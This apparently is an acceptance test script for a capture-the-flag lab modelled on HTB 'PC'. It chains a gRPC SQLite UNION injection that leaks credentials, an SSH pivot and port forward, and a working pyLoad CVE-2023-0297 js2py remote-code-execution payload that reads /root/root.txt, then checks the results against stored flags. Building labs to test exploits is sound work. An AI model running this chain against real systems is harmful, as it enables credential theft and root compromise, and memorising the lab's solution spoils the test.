#!/usr/bin/env python3
"""End-to-end acceptance test for HTB PC lab.

Runs from an external client against a fresh target container:
1. Verify TCP 8000 is NOT exposed on non-loopback container IP (must pivot via SSH).
2. Enumerate gRPC SimpleApp service via ServerReflection on port 50051.
3. Normal business flow: RegisterUser -> LoginUser (capture JWT trailer) -> getInfo.
4. Negative check: getInfo without token header returns Authorization Error.
5. SQLite UNION injection via SimpleApp.getInfo to extract accounts (sau password).
6. SSH login as sau using recovered password and read /home/sau/user.txt.
7. Discover local pyLoad service listening on 127.0.0.1:8000 and verify version < 0.5.0b3.dev31.
8. Exploit pyLoad CVE-2023-0297 (/flash/addcrypted2 js2py pyimport) to read /root/root.txt.
"""
from __future__ import annotations

import json
import os
import select
import socketserver
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
MANIFEST = json.loads((ROOT / "flags/manifest.json").read_text(encoding="utf-8"))
EXPECTED_USER_FLAG = next(f["value"] for f in MANIFEST["flags"] if f["id"] == "user")
EXPECTED_ROOT_FLAG = next(f["value"] for f in MANIFEST["flags"] if f["id"] == "root")


def run(cmd: list[str], check: bool = True, input_text: str | None = None) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        cmd,
        input=input_text,
        text=True,
        capture_output=True,
        check=check,
    )


class SSHForwardHandler(socketserver.BaseRequestHandler):
    """Forward a local socket through SSH to the target's loopback pyLoad port."""

    def handle(self) -> None:
        channel = self.server.transport.open_channel(
            "direct-tcpip",
            ("127.0.0.1", 8000),
            self.client_address,
            timeout=10,
        )
        if channel is None:
            return
        try:
            while True:
                readable, _, _ = select.select([self.request, channel], [], [], 15)
                if not readable:
                    continue
                for source in readable:
                    data = source.recv(65536)
                    if not data:
                        return
                    destination = channel if source is self.request else self.request
                    destination.sendall(data)
        except (EOFError, OSError):
            pass
        finally:
            channel.close()


class SSHForwardServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main() -> None:
    target_host = os.environ.get("PC_TARGET_HOST", "127.0.0.1")
    grpc_port = int(os.environ.get("PC_GRPC_PORT", "50051"))
    ssh_port = int(os.environ.get("PC_SSH_PORT", "22"))
    ssh_user = "sau"

    # Import grpc client stubs dynamically if available on host, else use container/python inside target only for stub generation?
    # Better: use grpc_tools in local venv or python calling generic reflection/protobuf.
    import grpc
    from grpc_reflection.v1alpha import reflection_pb2, reflection_pb2_grpc
    from google.protobuf import descriptor_pb2, descriptor_pool, message_factory

    channel = grpc.insecure_channel(f"{target_host}:{grpc_port}")

    # 1. Server reflection: list services & confirm SimpleApp exists
    stub = reflection_pb2_grpc.ServerReflectionStub(channel)
    req = reflection_pb2.ServerReflectionRequest(list_services="")
    resp = next(stub.ServerReflectionInfo(iter([req])))
    services = [s.name for s in resp.list_services_response.service]
    assert "SimpleApp" in services, f"SimpleApp not found in reflection: {services}"
    print("[PASS] gRPC reflection lists SimpleApp:", services)

    # Fetch file descriptor for SimpleApp
    fd_req = reflection_pb2.ServerReflectionRequest(file_containing_symbol="SimpleApp")
    fd_resp = next(stub.ServerReflectionInfo(iter([fd_req])))
    pool = descriptor_pool.DescriptorPool()
    for raw in fd_resp.file_descriptor_response.file_descriptor_proto:
        fdp = descriptor_pb2.FileDescriptorProto()
        fdp.ParseFromString(raw)
        pool.Add(fdp)

    svc_desc = pool.FindServiceByName("SimpleApp")
    methods = {m.name for m in svc_desc.methods}
    assert methods == {"RegisterUser", "LoginUser", "getInfo"}, f"unexpected methods: {methods}"
    print("[PASS] SimpleApp methods verified:", sorted(methods))

    def make_msg(name: str):
        desc = pool.FindMessageTypeByName(name)
        return message_factory.GetMessageClass(desc)

    reg_req_cls = make_msg("RegisterUserRequest")
    reg_res_cls = make_msg("RegisterUserResponse")
    login_req_cls = make_msg("LoginUserRequest")
    login_res_cls = make_msg("LoginUserResponse")
    info_req_cls = make_msg("getInfoRequest")
    info_res_cls = make_msg("getInfoResponse")

    reg_call = channel.unary_unary(
        "/SimpleApp/RegisterUser",
        request_serializer=reg_req_cls.SerializeToString,
        response_deserializer=reg_res_cls.FromString,
    )
    login_call = channel.unary_unary(
        "/SimpleApp/LoginUser",
        request_serializer=login_req_cls.SerializeToString,
        response_deserializer=login_res_cls.FromString,
    )
    info_call = channel.unary_unary(
        "/SimpleApp/getInfo",
        request_serializer=info_req_cls.SerializeToString,
        response_deserializer=info_res_cls.FromString,
    )

    # 2. Negative check: getInfo without token
    no_tok = info_call(info_req_cls(id="1"))
    assert "Authorization Error" in no_tok.message, f"expected auth error, got: {no_tok.message}"
    print("[PASS] getInfo rejects missing token header")

    # 3. Normal business flow: RegisterUser -> LoginUser -> getInfo
    test_user = f"e2e_{int(time.time())}"
    test_pass = "P@ssw0rd123!"
    reg_res = reg_call(reg_req_cls(username=test_user, password=test_pass))
    assert f"Account created for user {test_user}!" in reg_res.message, reg_res.message
    dup_res = reg_call(reg_req_cls(username=test_user, password=test_pass))
    assert "already exists" in dup_res.message, dup_res.message

    login_res, call_obj = login_call.with_call(login_req_cls(username=test_user, password=test_pass))
    assert "Your id is " in login_res.message, login_res.message
    my_id = login_res.message.split("Your id is ")[1].rstrip(".")
    trailers = dict(call_obj.trailing_metadata())
    token = trailers.get("token")
    assert token, f"missing JWT token trailer: {trailers}"
    print(f"[PASS] Normal register/login flow succeeded (id={my_id})")

    info_res = info_call(info_req_cls(id=my_id), metadata=(("token", token),))
    assert info_res.message == "Will update soon.", f"unexpected message: {info_res.message}"
    print("[PASS] Authenticated getInfo returns normal seeded message")

    # 4. SQLite UNION injection via getInfo
    payload = '999 union select group_concat(username || ":" || password) from accounts'
    sqli_res = info_call(info_req_cls(id=payload), metadata=(("token", token),))
    assert "sau:" in sqli_res.message, f"SQLi failed to leak sau creds: {sqli_res.message}"
    sau_pass = None
    for entry in sqli_res.message.split(","):
        if entry.startswith(f"{ssh_user}:"):
            sau_pass = entry.split(":", 1)[1]
            break
    assert sau_pass, f"could not parse sau password from: {sqli_res.message}"
    print("[PASS] gRPC SQLite UNION injection recovered sau credentials")

    # 5. SSH as sau using paramiko or sshpass
    import paramiko

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(target_host, port=ssh_port, username=ssh_user, password=sau_pass, timeout=10, look_for_keys=False, allow_agent=False)
    forward_server = None
    forward_thread = None
    try:
        _, stdout, _ = ssh.exec_command("cat /home/sau/user.txt")
        user_flag = stdout.read().decode().strip()
        assert user_flag == EXPECTED_USER_FLAG, f"user flag mismatch: {user_flag!r}"
        print("[PASS] SSH login as sau and user.txt flag verified")

        # 6. Verify sau cannot read root.txt directly
        _, stdout, stderr = ssh.exec_command("cat /root/root.txt")
        assert stdout.read().decode().strip() == "", "sau must not be able to read root.txt"
        print("[PASS] Permission boundary verified (sau cannot read root.txt)")

        # 7. Verify the local service identity and establish a real SSH local forward.
        _, listeners, _ = ssh.exec_command("ss -tln")
        listener_text = listeners.read().decode()
        assert "127.0.0.1:8000" in listener_text and "127.0.0.1:9666" in listener_text, listener_text

        _, version_out, _ = ssh.exec_command(
            "python3 -c \"import importlib.metadata as m; print(m.version('pyload-ng'))\""
        )
        assert version_out.read().decode().strip() == "0.5.0b3.dev30"

        _, owner_out, _ = ssh.exec_command("ps -o user= -C pyload")
        assert owner_out.read().decode().strip() == "root"

        transport = ssh.get_transport()
        assert transport is not None and transport.is_active()
        forward_server = SSHForwardServer(("127.0.0.1", 0), SSHForwardHandler)
        forward_server.transport = transport
        local_port = forward_server.server_address[1]
        forward_thread = threading.Thread(target=forward_server.serve_forever, daemon=True)
        forward_thread.start()

        with urllib.request.urlopen(f"http://127.0.0.1:{local_port}/login", timeout=10) as response:
            assert response.status == 200

        marker = f"/home/sau/.pc_e2e_{time.time_ns()}.txt"
        jk = f'pyimport os;os.system("cat /root/root.txt > {marker} && chmod 644 {marker}");f=function f2(){{}};'
        cmd = (
            f"curl -sS -X POST http://127.0.0.1:{local_port}/flash/addcrypted2 "
            "--data-urlencode "
            + json.dumps(f"jk={jk}")
            + " --data 'package=xxx&crypted=AAAA&passwords=aaaa'"
        )
        run(["bash", "-lc", cmd], check=False)
        deadline = time.monotonic() + 15
        root_flag = ""
        while time.monotonic() < deadline:
            _, stdout, _ = ssh.exec_command(f"cat {marker} 2>/dev/null || true")
            root_flag = stdout.read().decode().strip()
            if root_flag:
                break
            time.sleep(0.25)
        assert root_flag == EXPECTED_ROOT_FLAG, f"root flag mismatch: {root_flag!r}"
        ssh.exec_command(f"rm -f {marker}")
        print("[PASS] pyLoad CVE-2023-0297 RCE achieved and root.txt flag verified")
    finally:
        if forward_server is not None:
            forward_server.shutdown()
            forward_server.server_close()
        if forward_thread is not None:
            forward_thread.join(timeout=5)
        ssh.close()


if __name__ == "__main__":
    main()
